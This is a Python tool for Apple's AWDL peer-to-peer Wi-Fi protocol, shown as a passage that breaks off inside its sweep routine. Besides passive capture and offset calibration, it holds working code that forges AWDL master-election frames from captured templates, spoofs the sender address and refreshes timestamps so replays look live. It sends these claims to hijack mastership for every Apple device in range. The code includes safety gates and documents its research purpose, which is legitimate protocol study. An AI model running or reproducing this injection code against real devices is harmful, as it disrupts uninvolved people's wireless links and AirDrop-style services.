#!/usr/bin/env python3
"""Derive the AWDL election field layout from ground truth, and observe or
inject master-election claims against it.

SUPERSESSION. Only the `calibrate` subcommand is current. `listen`, `inject`
and `sweep` are superseded by matrix.py, driven by session.py, which run the
same class of experiment with a thirteen-variant matrix, a bystander check and
an offline self-test. They are kept here because `calibrate` is the tool that
established the offsets every other file in this component hard-codes, and it
is only intelligible alongside the three subcommands it was written to serve.
Use `calibrate` to re-derive the layout on your own hardware; use matrix.py to
run an experiment.

The organising principle is that AWDL is undocumented, and that the published
byte layouts for the two election records come from third-party reverse
engineering. So this tool does not hard-code a field layout it cannot check:

  1. `listen`    parses the element chain structurally, which is certain, and
                 dumps the raw value bytes without interpreting them.
                 Superseded by matrix.py.
  2. `calibrate` takes values read off the receiver's own log and searches the
                 captured element bytes for them at every offset, width and
                 endianness, keeping only hits that land at the same offset in
                 every sample. The layout is DERIVED from ground truth on your
                 hardware rather than assumed. CURRENT, and the offline
                 subcommand: it needs a capture and a set of known values, and
                 no radio.
  3. `inject`    rewrites only the offsets calibration confirmed, inside a
                 genuine captured frame used as a template, so everything not
                 under test stays byte-identical to a frame the receiver has
                 already accepted. Superseded by matrix.py.
  4. `sweep`     varies counter against metric on a schedule and writes a CSV
                 timeline, so the field precedence is settled by controlled
                 experiment rather than by reading spilled registers.
                 Superseded by matrix.py, whose V10 and V11 answer the same
                 question with the two records made to disagree.

Point 4 is why the file exists at all. Static analysis of the shipped native
library recovers the election function, the score constructor and the eviction
path, but NOT the field precedence: the comparison is inlined across stack
slots in a 1514-instruction function.

FRAME STRUCTURE
    An AWDL action frame is a 24-byte 802.11 management header, a 16-byte AWDL
    fixed header, then a chain of elements beginning 40 bytes in. Each element
    is a type byte, a 16-bit little-endian length, and the value.

    Election state travels in two records, and genuine devices keep them
    consistent, which is exactly why passive listening cannot say which one
    governs a decision:

      Element 5, the version-1 record, 21 bytes of value. Carries a hop
      distance, the elected leader's address, the leader's metric and the
      sender's own metric.

      Element 24, the version-2 record, 40 bytes of value. Carries the elected
      leader, the neighbour credited with that leader, an election counter, a
      hop distance, the leader's metric, and the sender's own metric and
      counter.

    A hop distance of zero claims leadership, one records direct reception of
    the leader's own frame, and two records reception through a neighbour.

    The offsets within those values are deliberately NOT hard-coded here. That
    is what DEFAULT_MAP being empty means, and what `calibrate` is for. The
    offsets this project settled on, and which matrix.py hard-codes, are:
    element 5 distance at 3, leader at 5, leader metric at 11, sender metric at
    15; element 24 leader at 0, crediting neighbour at 6, counter at 12,
    distance at 16, leader metric at 20, sender metric at 24, sender counter at
    36. Re-derive them with `calibrate` rather than trusting that list.

SAFETY
    `listen` and `calibrate` transmit nothing. `inject` and `sweep` do, and an
    accepted election claim takes over AWDL mastership for every Apple device
    in range, not only the devices under test: one ambient capture on channel
    44 held five uninvolved peers. Both therefore refuse to transmit unless
    --rf-isolated-confirmed is passed, and both print what they intend to send
    first.

    Regulatory. The reported study injected at 1.00 dBm, which is 22 dB below
    the 23 dBm indoor ceiling in force for the channel used. This file does not
    set the transmit power. Set it before the first transmitting run, verify it
    was accepted, and never raise it:

        sudo iw phy phy1 set txpower fixed 100 \\
          || sudo iw dev wlan1 set txpower fixed 100
        iw dev wlan1 info      # confirm the figure came down

REQUIREMENTS
    Python 3, standard library only: socket, struct, csv. No scapy.
    A monitor-mode Wi-Fi adapter on Linux for `listen`, `inject` and `sweep`.
    Linux only, because it opens an AF_PACKET raw socket.
    Root for those three subcommands; `calibrate` also opens a socket and so
    needs root as written, though the search itself is pure.
    The receiver's own log, over adb, to supply the values `calibrate` matches.

USAGE
    sudo python3 awdl_election.py {listen|calibrate|inject|sweep} --iface IFACE

    Bring the adapter up first:

        sudo ip link set wlan1 down
        sudo iw dev wlan1 set type monitor
        sudo ip link set wlan1 up
        sudo iw dev wlan1 set channel 44

    1. See what is on the air. Transmits nothing. Superseded by matrix.py.

        sudo python3 awdl_election.py listen --iface wlan1 --duration 60

    2. Pin the field offsets against values visible in the receiver's own log.
       This is the current subcommand. On the handset, read the values first:

        adb logcat -s mosey_daemon | grep master_counter

       then match them:

        sudo python3 awdl_election.py calibrate --iface wlan1 --duration 30 \\
             --expect counter=203900 --expect metric=510 --expect distance=0

       Each line of output that names a stable offset is printed as a ready
       --map argument. An offset that is not confirmed here must not be
       injected.

    3. Dry run: build the frames, print them, transmit nothing. Superseded.

        sudo python3 awdl_election.py inject --iface wlan1 --mode phantom \\
             --map v2.master_counter=12:4:little \\
             --map v2.master_metric=20:4:little --dry-run

    4. For real. Superseded by matrix.py --variant V0 --transmit.

        sudo python3 awdl_election.py inject --iface wlan1 --mode phantom \\
             --map v2.master_counter=12:4:little \\
             --map v2.master_metric=20:4:little \\
             --counter-delta 100000 --rate-ms 300 --duration 30 \\
             --rf-isolated-confirmed

    5. Settle the field ordering. Superseded by matrix.py V10 and V11.

        sudo python3 awdl_election.py sweep --iface wlan1 --dwell 20 \\
             --map v2.master_counter=12:4:little \\
             --map v2.master_metric=20:4:little \\
             --csv sweep.csv --rf-isolated-confirmed

    Correlate any transmitting run against the receiver:

        adb logcat -v epoch -s mosey_daemon | tee victim.log
        grep -E "New master has been elected|doesn't think it's a master" \\
             victim.log
"""

import argparse
import csv
import os
import socket
import struct
import sys
import time

# ---------------------------------------------------------------------------
# AWDL constants. These are taken from this project's own captures and from the
# shipped binary, not from anyone's documentation.
# ---------------------------------------------------------------------------
ACTION_CATEGORY_VENDOR = 0x7F          # 802.11 vendor-specific action
APPLE_OUI = b"\x00\x17\xf2"            # present in every AWDL frame held here
AWDL_TYPE = 0x08                       # the vendor type byte, body offset 4
AWDL_VERSION_FIXED = 0x10              # legacy compatibility constant, v1.0
AWDL_BSSID = b"\x00\x25\x00\xff\x94\x73"   # 802.11 addr3 of every AWDL frame

SUBTYPE_PSF = 0                        # Periodic Sync Frame
SUBTYPE_MIF = 3                        # Master Indication Frame
SUBTYPE_NAMES = {0: "PSF", 3: "MIF"}

TLV_ELECTION_PARAMS = 5                # version-1 record, value length 21
TLV_ELECTION_PARAMS_V2 = 24            # version-2 record, value length 40
TLV_SYNC_PARAMS = 4
TLV_CHAN_SEQ = 18
TLV_VERSION = 0x15

TU_MICROSECONDS = 1024                 # confirmed from the binary: TU << 10 us

# Field offsets inside the element VALUE bytes. Deliberately empty, and that
# emptiness is the point of the file: `inject` refuses to run with an empty map,
# so an offset that has not been confirmed by `calibrate` on the operator's own
# hardware cannot be written. Fill it from calibrate's output.
DEFAULT_MAP = {
    # "v2.master_counter": (offset, width, "little"),
    # "v2.master_metric":  (offset, width, "little"),
    # "v2.distance":       (offset, width, "little"),
    # "v2.master_addr":    (offset, 6, "mac"),
    # "v1.top_master_addr":(offset, 6, "mac"),
    # "v1.distance":       (offset, width, "little"),
}


# ---------------------------------------------------------------------------
# radiotap and 802.11
# ---------------------------------------------------------------------------
def parse_radiotap(buf):
    """Parse a radiotap header far enough to skip it and report signal strength.

    buf  the captured packet, radiotap header first.

    Returns (header_length, dbm_antenna_signal), either element possibly None:
    (None, None) when the first eight bytes are not a plausible header, and
    (length, None) when the header carries no signal field. Nothing else in the
    header is needed.

    The length is a 16-bit little-endian field at offset 2 and is variable, so
    it is read rather than assumed. The present words chain on bit 31, and each
    field has its own size and alignment, so the signal at bit 5 is not at a
    fixed offset: the layout list gives (size, alignment) for bits 0 to 5 in
    order.
    """
    if len(buf) < 8:
        return None, None
    _ver, _pad, rt_len, present = struct.unpack_from("<BBHI", buf, 0)
    if rt_len < 8 or rt_len > len(buf):
        return None, None

    # walk the present-word chain
    off = 8
    presents = [present]
    while presents[-1] & (1 << 31):
        if off + 4 > len(buf):
            return rt_len, None
        (nxt,) = struct.unpack_from("<I", buf, off)
        presents.append(nxt)
        off += 4

    # field sizes/alignments for the bits we care about, in order
    # 0 TSFT(8,8) 1 Flags(1,1) 2 Rate(1,1) 3 Channel(4,2) 4 FHSS(2,2)
    # 5 dBm antenna signal(1,1)
    layout = [(8, 8), (1, 1), (1, 1), (4, 2), (2, 2), (1, 1)]
    pos = off
    for bit, (size, align) in enumerate(layout):
        if not (presents[0] & (1 << bit)):
            continue
        pad = (-pos) % align
        pos += pad
        if pos + size > len(buf):
            return rt_len, None
        if bit == 5:
            return rt_len, struct.unpack_from("<b", buf, pos)[0]
        pos += size
    return rt_len, None


def build_radiotap():
    """An 8-byte radiotap header declaring no fields, for prepending to injects.

    Returns 8 bytes: version 0, pad 0, length 8, an all-zero present word.
    Injected frames need a radiotap header in front of them or the driver reads
    the start of the 802.11 header as metadata and the frame is destroyed.
    Accepted by the injection-capable drivers used here.
    """
    return struct.pack("<BBHI", 0, 0, 8, 0)


def mac_str(b):
    """Six bytes to the usual colon-separated lower-case text form."""
    return ":".join(f"{x:02x}" for x in b)


def mac_bytes(s):
    """A MAC address in text form to six raw bytes.

    s  colon- or hyphen-separated. Raises ValueError if it is not six groups,
    and ValueError from int() if a group is not hexadecimal.
    """
    parts = s.replace("-", ":").split(":")
    if len(parts) != 6:
        raise ValueError(f"bad MAC: {s}")
    return bytes(int(p, 16) for p in parts)


def parse_dot11_action(frame):
    """Parse an AWDL vendor-specific action frame into its parts, else None.

    frame  the 802.11 frame with the radiotap header already removed.

    Returns a dict, or None if this is not an AWDL action frame. Keys and the
    offsets they come from, all relative to the start of the 802.11 frame:

      addr1                  frame[4:10], the destination
      addr2                  frame[10:16], the transmitter
      addr3                  frame[16:22], the AWDL BSSID
      version                body offset 5, that is frame offset 29
      subtype                body offset 6, frame offset 30. 0 is a periodic
                             sync frame, 3 a master indication frame
      phy_tx, target_tx      the two AWDL timestamps, body offsets 8 and 12,
                             each u32 little-endian
      tlv_offset_in_frame    40, that is 24 of 802.11 header plus 16 of AWDL
                             fixed header. Where the element chain begins
      tlvs                   the parsed chain, see parse_tlvs
      frame                  the original bytes, kept so a template can be
                             rewritten in place

    Four conditions must all hold, because the first alone matches every action
    frame on the channel: management type with the action subtype, the
    vendor-specific category 0x7f, Apple's OUI, and the AWDL type byte 0x08.
    """
    if len(frame) < 24:
        return None
    fc = frame[0]
    # type 0 (management), subtype 13 (Action) -> 0xD0
    if fc & 0xFC != 0xD0:
        return None
    addr1 = frame[4:10]
    addr2 = frame[10:16]
    addr3 = frame[16:22]
    body = frame[24:]
    if len(body) < 12:
        return None
    if body[0] != ACTION_CATEGORY_VENDOR or body[1:4] != APPLE_OUI:
        return None
    if body[4] != AWDL_TYPE:
        return None
    version, subtype, _rsvd = body[5], body[6], body[7]
    phy_tx, target_tx = struct.unpack_from("<II", body, 8)
    return {
        "addr1": addr1, "addr2": addr2, "addr3": addr3,
        "version": version, "subtype": subtype,
        "phy_tx": phy_tx, "target_tx": target_tx,
        "tlv_offset_in_frame": 24 + 16,
        "tlvs": parse_tlvs(body[16:], 24 + 16),
        "frame": frame,
    }


def parse_tlvs(buf, base_offset):
    """Walk an AWDL element chain: type u8, length u16 little-endian, value.

    buf          the chain bytes alone, that is the frame from offset 40 on.
    base_offset  the absolute offset of buf within the frame, so the offsets
                 returned can be used to rewrite the frame in place.

    Returns a list of (type, length, value_bytes, absolute_value_offset). The
    walk stops at the first element whose declared length runs past the end of
    buf, rather than raising, so a truncated capture yields what it can.
    """
    out = []
    i = 0
    while i + 3 <= len(buf):
        t = buf[i]
        (ln,) = struct.unpack_from("<H", buf, i + 1)
        v = buf[i + 3: i + 3 + ln]
        if len(v) != ln:
            break
        out.append((t, ln, v, base_offset + i + 3))
        i += 3 + ln
    return out


def get_tlv(pkt, tlv_type):
    """The first element of a given type in a parsed frame, or None.

    pkt       a dict from parse_dot11_action.
    tlv_type  the element type number, e.g. 5 or 24.

    Returns (type, length, value_bytes, absolute_value_offset) or None.
    """
    for t, ln, v, off in pkt["tlvs"]:
        if t == tlv_type:
            return (t, ln, v, off)
    return None


# ---------------------------------------------------------------------------
# socket
# ---------------------------------------------------------------------------
def open_socket(iface, timeout=1.0):
    """A raw AF_PACKET socket bound to one interface, for capture and injection.

    iface    the monitor-mode interface name.
    timeout  receive timeout in seconds, so a quiet channel does not block.

    Returns the socket. Raises PermissionError when not root and OSError when
    the interface does not exist. Protocol 0x0003 is ETH_P_ALL.
    """
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
    s.bind((iface, 0))
    s.settimeout(timeout)
    return s


def require_root():
    """Exit unless running as root. Monitor mode and raw sockets both need it."""
    if os.geteuid() != 0:
        sys.exit("must run as root (monitor mode and raw sockets)")


# ---------------------------------------------------------------------------
# listen. SUPERSEDED by matrix.py, which listens as part of every run.
# ---------------------------------------------------------------------------
def cmd_listen(args):
    """Print every AWDL election element heard, and a per-peer summary at the end.

    args  the parsed command line: iface, src, duration.

    Transmits nothing. Returns None; runs until --duration expires or until
    interrupted. Raw element values are printed as hex and never interpreted,
    because interpreting them is exactly what `calibrate` exists to justify.

    SUPERSEDED by matrix.py, which performs the same listening as part of
    choosing its template and prints a room census as well.
    """
    require_root()
    s = open_socket(args.iface)
    seen = {}
    t_end = time.time() + args.duration if args.duration else None
    print(f"listening on {args.iface}; ctrl-c to stop")
    print("press on until you have several frames from the incumbent master\n")
    try:
        while t_end is None or time.time() < t_end:
            try:
                raw = s.recv(4096)
            except socket.timeout:
                continue
            rt_len, rssi = parse_radiotap(raw)
            if rt_len is None:
                continue
            pkt = parse_dot11_action(raw[rt_len:])
            if not pkt:
                continue
            src = mac_str(pkt["addr2"])
            rec = seen.setdefault(src, {"count": 0, "subtypes": set()})
            rec["count"] += 1
            rec["subtypes"].add(pkt["subtype"])
            rec["rssi"] = rssi
            ep = get_tlv(pkt, TLV_ELECTION_PARAMS)
            ep2 = get_tlv(pkt, TLV_ELECTION_PARAMS_V2)
            if not (ep or ep2):
                continue
            print(f"[{time.strftime('%H:%M:%S')}] {src}  "
                  f"{SUBTYPE_NAMES.get(pkt['subtype'], pkt['subtype'])}  "
                  f"{rssi if rssi is not None else '?'} dBm  "
                  f"tlvs={[t for t, _, _, _ in pkt['tlvs']]}")
            if ep:
                print(f"    TLV  5 (len {ep[1]:2d}) {ep[2].hex(' ')}")
            if ep2:
                print(f"    TLV 24 (len {ep2[1]:2d}) {ep2[2].hex(' ')}")
    except KeyboardInterrupt:
        pass
    print("\n--- peers seen ---")
    for src, rec in sorted(seen.items(), key=lambda kv: -kv[1]["count"]):
        st = ",".join(SUBTYPE_NAMES.get(x, str(x)) for x in sorted(rec["subtypes"]))
        print(f"  {src}  frames={rec['count']:4d}  {rec.get('rssi')} dBm  {st}")
    print("\nAmbient peers other than your own devices mean the lab is not "
          "RF-isolated. See the safety notes in the component README.")


# ---------------------------------------------------------------------------
# calibrate. CURRENT. Derives the field layout from values read off the
# receiver's own log, so nothing is assumed about a byte layout that is only
# known from third-party reverse engineering.
# ---------------------------------------------------------------------------
def search_value(value, blob):
    """Every (offset, width, endianness) at which `value` appears in `blob`.

    value  a non-negative integer read off the receiver's own log.
    blob   the raw element value bytes from one captured frame.

    Returns a list of (offset, width, endianness) triples, offsets relative to
    the start of the element value. Widths 1, 2, 3, 4 and 8 are tried in both
    byte orders, and every occurrence of each encoding is reported, so a value
    that happens to appear twice yields two hits and the caller decides.

    Deliberately generous. Narrowing happens in cmd_calibrate, by intersecting
    the hits across many samples, which is what makes a coincidence at one
    offset in one frame fail to survive.
    """
    hits = []
    for width in (1, 2, 3, 4, 8):
        for endian in ("little", "big"):
            try:
                enc = value.to_bytes(width, endian)
            except OverflowError:
                continue
            start = 0
            while True:
                i = blob.find(enc, start)
                if i < 0:
                    break
                hits.append((i, width, endian))
                start = i + 1
    return hits


def cmd_calibrate(args):
    """Derive the election field offsets by matching known values in the air.

    args  the parsed command line: iface, src, expect, duration, samples.

    Transmits nothing. Returns None; prints one block per election record. For
    each --expect name=value, every (offset, width, endianness) at which the
    value appears in EVERY sample is printed, already formatted as the --map
    argument that would pin it. A value with no offset common to all samples is
    reported as not found rather than guessed at.

    Also prints which byte positions vary across the samples, because the
    election counter must be one of them and a field that never moves is not a
    counter.

    Exits with a message when no --expect was given, or when no election
    element was captured at all.

    This is the subcommand the rest of the component depends on: the offsets
    matrix.py hard-codes were derived this way, and re-deriving them on new
    hardware is the correct way to check them.
    """
    require_root()
    expect = {}
    for item in args.expect:
        k, _, v = item.partition("=")
        expect[k.strip()] = int(v, 0)
    if not expect:
        sys.exit("give at least one --expect name=value read from the victim's logcat")

    s = open_socket(args.iface)
    samples = []
    t_end = time.time() + args.duration
    print(f"collecting election TLVs for {args.duration}s ...")
    while time.time() < t_end and len(samples) < args.samples:
        try:
            raw = s.recv(4096)
        except socket.timeout:
            continue
        rt_len, rssi = parse_radiotap(raw)
        if rt_len is None:
            continue
        pkt = parse_dot11_action(raw[rt_len:])
        if not pkt:
            continue
        if args.src and mac_str(pkt["addr2"]) != args.src.lower():
            continue
        ep = get_tlv(pkt, TLV_ELECTION_PARAMS)
        ep2 = get_tlv(pkt, TLV_ELECTION_PARAMS_V2)
        if ep or ep2:
            samples.append((mac_str(pkt["addr2"]), rssi, ep, ep2))

    if not samples:
        sys.exit("no election TLVs captured; wrong channel, or nothing is transmitting")

    print(f"{len(samples)} samples\n")
    for label, tlv_idx, tlv_no in (("v1", 2, 5), ("v2", 3, 24)):
        blobs = [smp[tlv_idx][2] for smp in samples if smp[tlv_idx]]
        if not blobs:
            print(f"TLV {tlv_no}: not present")
            continue
        print(f"=== TLV {tlv_no} ({label}), {len(blobs)} samples, "
              f"value length {len(blobs[0])} ===")
        for name, val in expect.items():
            # a hit only counts if it lands at the same offset in every sample
            per = [set(search_value(val, b)) for b in blobs]
            common = set.intersection(*per) if per else set()
            if common:
                for off, width, endian in sorted(common):
                    print(f"  {name:<10} = {val:<10} at value offset {off:2d} "
                          f"width {width} {endian}   -->  "
                          f"--map {label}.{name}={off}:{width}:{endian}")
            else:
                print(f"  {name:<10} = {val:<10} not found at a stable offset")
        # show which bytes vary across samples; the counter should be one of them
        if len(blobs) > 1:
            varying = [i for i in range(len(blobs[0]))
                       if len({b[i] for b in blobs if len(b) > i}) > 1]
            print(f"  bytes that vary across samples: {varying}")
        print()
    print("Pin the offsets you trust and pass them to `inject --map ...`.\n"
          "A field whose offset is not confirmed here must not be injected.")


# ---------------------------------------------------------------------------
# frame construction
# ---------------------------------------------------------------------------
def parse_map(items):
    """Turn --map arguments into a field map.

    items  a list of "name=offset:width:endian" strings, or None. name is
           "v1." or "v2." followed by a field name; endian is "little", "big"
           or "mac" for a six-byte address.

    Returns {name: (offset, width, endian)}, starting from DEFAULT_MAP, which is
    empty by design. Raises SystemExit on a malformed spec, because injecting
    into a misread offset is worse than not injecting.
    """
    m = dict(DEFAULT_MAP)
    for item in items or []:
        name, _, spec = item.partition("=")
        parts = spec.split(":")
        if len(parts) != 3:
            raise SystemExit(f"bad --map {item}; want name=offset:width:endian")
        off, width, endian = int(parts[0], 0), int(parts[1], 0), parts[2]
        m[name.strip()] = (off, width, endian)
    return m


def apply_field(frame, tlv_value_offset, spec, value):
    """Return a new frame with one calibrated field overwritten in place.

    frame             the whole 802.11 frame.
    tlv_value_offset  the absolute offset of the element's value within it, as
                      returned by parse_tlvs.
    spec              (offset_within_value, width, endian) from the field map.
    value             an int, or a MAC as text or six bytes when endian is
                      "mac".

    Returns a new bytes object of the same length: only bytes that already exist
    are overwritten, so no length field is ever disturbed.

    Raises ValueError if a "mac" field is not six bytes, or from int.to_bytes if
    the value does not fit the declared width.
    """
    off, width, endian = spec
    at = tlv_value_offset + off
    buf = bytearray(frame)
    if endian == "mac":
        enc = value if isinstance(value, bytes) else mac_bytes(value)
        if len(enc) != 6:
            raise ValueError("MAC field must be 6 bytes")
    else:
        enc = int(value).to_bytes(width, endian)
    buf[at:at + len(enc)] = enc
    return bytes(buf)


def set_seq(frame, seq):
    """Write the 802.11 sequence number at frame offset 22.

    seq occupies the top 12 bits of the sequence control field, hence the mask
    and the shift by 4. Returns a new bytes object of the same length.
    """
    buf = bytearray(frame)
    struct.pack_into("<H", buf, 22, (seq & 0x0FFF) << 4)
    return bytes(buf)


def set_src(frame, mac):
    """Write 802.11 addr2, the transmitter address, at frame offsets 10 to 15.

    mac  six raw bytes. Returns a new bytes object of the same length.
    """
    buf = bytearray(frame)
    buf[10:16] = mac
    return bytes(buf)


def bump_tsf(frame, awdl_body_off, delta_us):
    """Advance the two AWDL timestamp fields so a replay does not look stale.

    frame          the whole 802.11 frame.
    awdl_body_off  the offset of the AWDL fixed header within it, that is 24.
    delta_us       microseconds to add.

    Returns a new bytes object of the same length. The two timestamps sit at
    body offsets 8 and 12, each u32 little-endian, so at frame offsets 32 and
    36; both are advanced with 32-bit wraparound. The receiver reads them, and a
    template replayed with a stale timestamp may be discarded.
    """
    buf = bytearray(frame)
    phy_off = awdl_body_off + 8
    phy, target = struct.unpack_from("<II", buf, phy_off)
    struct.pack_into("<II", buf, phy_off,
                     (phy + delta_us) & 0xFFFFFFFF,
                     (target + delta_us) & 0xFFFFFFFF)
    return bytes(buf)


def capture_template(iface, seconds, src=None, subtype=SUBTYPE_MIF):
    """Capture a genuine election frame to use as the injection template.

    iface    the monitor-mode interface.
    seconds  how long to listen for.
    src      only accept frames from this sender address, or None for any.
    subtype  the AWDL subtype to prefer, 3 for a master indication frame.

    Returns a parsed frame dict from parse_dot11_action, or None if nothing
    suitable was heard. Without --src it keeps looking for the whole window and
    returns the last match; with --src it returns the first.

    Copying a genuine frame rather than building one is the method: everything
    not under test then stays byte-identical to a frame the receiver has already
    accepted.
    """
    s = open_socket(iface)
    t_end = time.time() + seconds
    best = None
    while time.time() < t_end:
        try:
            raw = s.recv(4096)
        except socket.timeout:
            continue
        rt_len, rssi = parse_radiotap(raw)
        if rt_len is None:
            continue
        pkt = parse_dot11_action(raw[rt_len:])
        if not pkt or pkt["subtype"] != subtype:
            continue
        if src and mac_str(pkt["addr2"]) != src.lower():
            continue
        if get_tlv(pkt, TLV_ELECTION_PARAMS_V2) or get_tlv(pkt, TLV_ELECTION_PARAMS):
            best = pkt
            if src:
                break
    return best


def read_current(pkt, fmap, name):
    """Read one calibrated field out of a captured frame.

    pkt   a parsed frame dict.
    fmap  the field map from parse_map.
    name  "v1.something" or "v2.something"; the prefix selects element 5 or 24.

    Returns an int, or six raw bytes for a "mac" field, or None when the element
    is absent, the name is not in the map, or the field would run past the end
    of the value.
    """
    label, _, _field = name.partition(".")
    tlv_no = TLV_ELECTION_PARAMS if label == "v1" else TLV_ELECTION_PARAMS_V2
    tlv = get_tlv(pkt, tlv_no)
    if not tlv or name not in fmap:
        return None
    off, width, endian = fmap[name]
    v = tlv[2]
    if off + width > len(v):
        return None
    if endian == "mac":
        return v[off:off + 6]
    return int.from_bytes(v[off:off + width], endian)


# ---------------------------------------------------------------------------
# inject. SUPERSEDED by matrix.py, whose V0 is the same experiment with a
# bystander check, a saved frame and a run manifest.
# ---------------------------------------------------------------------------
def build_claim(pkt, fmap, mode, counter, metric, distance, master_addr, src_mac):
    """Rewrite a captured frame into an election claim, using only mapped fields.

    pkt          a parsed frame dict to use as the template.
    fmap         the field map from parse_map. A field absent from the map is
                 never written, which is how an unconfirmed offset stays
                 untouched.
    mode         "self" to claim mastery for src_mac, "phantom" to assert that
                 a third address is master.
    counter      the election counter to write.
    metric       the metric to write.
    distance     the hop distance to write: 0 claims leadership, 1 records
                 direct reception.
    master_addr  six raw bytes, the address to name as leader.
    src_mac      six raw bytes for 802.11 addr2, or None to keep the template's.

    Returns a new bytes object of the same length as the template. The fields
    written, when and only when the map names them, are v2.master_counter,
    v2.master_metric, v2.distance, v1.distance, v2.master_addr,
    v1.top_master_addr, and in "self" mode v2.other_addr. Both records are
    written where the map covers them, because rewriting only the version-2
    record leaves the version-1 record still naming the genuine master.
    """
    frame = pkt["frame"]
    ep = get_tlv(pkt, TLV_ELECTION_PARAMS)
    ep2 = get_tlv(pkt, TLV_ELECTION_PARAMS_V2)

    def put(name, value):
        nonlocal frame
        if value is None or name not in fmap:
            return
        label = name.split(".")[0]
        tlv = ep if label == "v1" else ep2
        if not tlv:
            return
        # recompute the TLV offset against the frame we are mutating
        frame = apply_field(frame, tlv[3], fmap[name], value)

    if src_mac:
        frame = set_src(frame, src_mac)

    put("v2.master_counter", counter)
    put("v2.master_metric", metric)
    put("v2.distance", distance)
    put("v1.distance", distance)
    if master_addr is not None:
        put("v2.master_addr", master_addr)
        put("v1.top_master_addr", master_addr)
        if mode == "self":
            put("v2.other_addr", master_addr)
    return frame


def cmd_inject(args):
    """Capture a template, build an election claim from it, and transmit it.

    args  the parsed command line.

    Returns None. Refuses to run at all with an empty field map, refuses to
    transmit without --rf-isolated-confirmed, and with --dry-run prints the
    frame bytes and the two election records and stops.

    While transmitting it advances the sequence number and the two AWDL
    timestamps on every frame, so the claim looks live rather than replayed, and
    it prints the start epoch, which is what the receiver's log is correlated
    against afterwards.

    SUPERSEDED by matrix.py --variant V0 --transmit, which does the same thing
    with a bystander check, a saved copy of the exact frame, a run manifest and
    an offline self-test.
    """
    require_root()
    fmap = parse_map(args.map)
    if not fmap:
        sys.exit("no field map. Run `calibrate` first and pass --map entries.\n"
                 "Injecting into offsets you have not confirmed is exactly the "
                 "mistake the parser calibration note is about.")

    print("capturing a template frame from the air ...")
    pkt = capture_template(args.iface, args.template_seconds, args.src)
    if not pkt:
        sys.exit("no template frame captured; check channel and that the "
                 "devices have Quick Share / AirDrop open")

    incumbent = mac_str(pkt["addr2"])
    cur_counter = read_current(pkt, fmap, "v2.master_counter")
    cur_metric = read_current(pkt, fmap, "v2.master_metric")
    print(f"template from {incumbent}: counter={cur_counter} metric={cur_metric}")

    counter = args.counter
    if counter is None:
        if cur_counter is None:
            sys.exit("could not read the incumbent counter; give --counter")
        counter = cur_counter + args.counter_delta
    metric = args.metric if args.metric is not None else cur_metric

    src_mac = mac_bytes(args.src_mac) if args.src_mac else pkt["addr2"]
    if args.mode == "self":
        master_addr = src_mac
        distance = 0
    else:  # phantom: assert that a third, possibly nonexistent, device is master
        master_addr = mac_bytes(args.phantom_addr)
        distance = 1

    print(f"mode={args.mode} src={mac_str(src_mac)} "
          f"master_addr={mac_str(master_addr)} counter={counter} "
          f"metric={metric} distance={distance}")
    print(f"rate={args.rate_ms} ms, duration={args.duration}s")

    if args.dry_run:
        frame = build_claim(pkt, fmap, args.mode, counter, metric, distance,
                            master_addr, src_mac)
        print("\nDRY RUN, nothing transmitted. Frame bytes:")
        print(frame.hex(" "))
        show = parse_dot11_action(frame)
        if show:
            for t, ln, v, _off in show["tlvs"]:
                if t in (TLV_ELECTION_PARAMS, TLV_ELECTION_PARAMS_V2):
                    print(f"  TLV {t:2d} (len {ln:2d}) {v.hex(' ')}")
        return

    if not args.rf_isolated_confirmed:
        sys.exit("refusing to transmit. Election claims affect every Apple "
                 "device in range. Confirm RF isolation and pass "
                 "--rf-isolated-confirmed.")

    s = open_socket(args.iface)
    rt = build_radiotap()
    seq = 0
    sent = 0
    t0 = time.time()
    t_end = t0 + args.duration
    print(f"\ntransmitting from {time.strftime('%H:%M:%S')} "
          f"(epoch {t0:.3f}) -- note this for the logcat correlation")
    try:
        while time.time() < t_end:
            elapsed_us = int((time.time() - t0) * 1_000_000)
            frame = build_claim(pkt, fmap, args.mode, counter, metric,
                                distance, master_addr, src_mac)
            frame = bump_tsf(frame, pkt["tlv_offset_in_frame"] - 16, elapsed_us)
            frame = set_seq(frame, seq)
            s.send(rt + frame)
            seq = (seq + 1) & 0x0FFF
            sent += 1
            if args.counter_increment:
                counter += args.counter_increment
            time.sleep(args.rate_ms / 1000.0)
    except KeyboardInterrupt:
        pass
    t1 = time.time()
    print(f"stopped at {time.strftime('%H:%M:%S')} (epoch {t1:.3f}); "
          f"{sent} frames in {t1 - t0:.1f}s")
    print("\nNow check the victim:")
    print('  grep -E "New master has been elected|does not think" victim.log')
    print("Expected if the claim was accepted: an election to "
          f"{mac_str(master_addr)}.")
    print("Retention note: the daemon evicts a peer once it has not been heard "
          "from for 96 availability windows. With aw_period = 16 TU that is "
          f"{96 * 16 * TU_MICROSECONDS / 1e6:.3f} s, so a rate slower than "
          "that loses the claim.")


# ---------------------------------------------------------------------------
# sweep. SUPERSEDED by matrix.py, whose V10 and V11 settle the same question by
# making the two election records disagree in both directions.
# ---------------------------------------------------------------------------
def cmd_sweep(args):
    """Vary counter against metric on a schedule and write a CSV timeline.

    args  the parsed command line.

    Returns None. Without --rf-isolated-confirmed it prints the planned schedule
    and transmits nothing, which is the safe way to inspect it.

    Six cells, each held for --dwell seconds with --gap seconds of quiet
    between: the four combinations of a winning and losing counter against a
    winning and losing metric, plus two cells holding the counter equal so the
    metric alone can act as a tie-break. Exactly one thing varies against the
    incumbent per cell, which is what makes the field precedence readable.

    A counter high and metric low cell winning while counter low and metric high
    loses means the counter is compared first. The two equal-counter cells then
    show whether the metric is the tie-break.

    SUPERSEDED by matrix.py V10 and V11, which answer the same question by
    making the two records disagree rather than by sweeping one record.
    """
    require_root()
    fmap = parse_map(args.map)
    if not fmap:
        sys.exit("run `calibrate` first and pass --map entries")

    print("capturing a template frame ...")
    pkt = capture_template(args.iface, args.template_seconds, args.src)
    if not pkt:
        sys.exit("no template frame captured")
    cur_counter = read_current(pkt, fmap, "v2.master_counter") or 0
    cur_metric = read_current(pkt, fmap, "v2.master_metric") or 0
    print(f"incumbent {mac_str(pkt['addr2'])}: "
          f"counter={cur_counter} metric={cur_metric}")

    # 2x2 plus two controls. The question is which field the comparison reads
    # first, so vary exactly one at a time against the incumbent.
    cells = [
        ("counter_high_metric_low",  cur_counter + args.delta, max(cur_metric - 20, 0)),
        ("counter_low_metric_high",  max(cur_counter - 20, 0), cur_metric + 20),
        ("counter_high_metric_high", cur_counter + args.delta, cur_metric + 20),
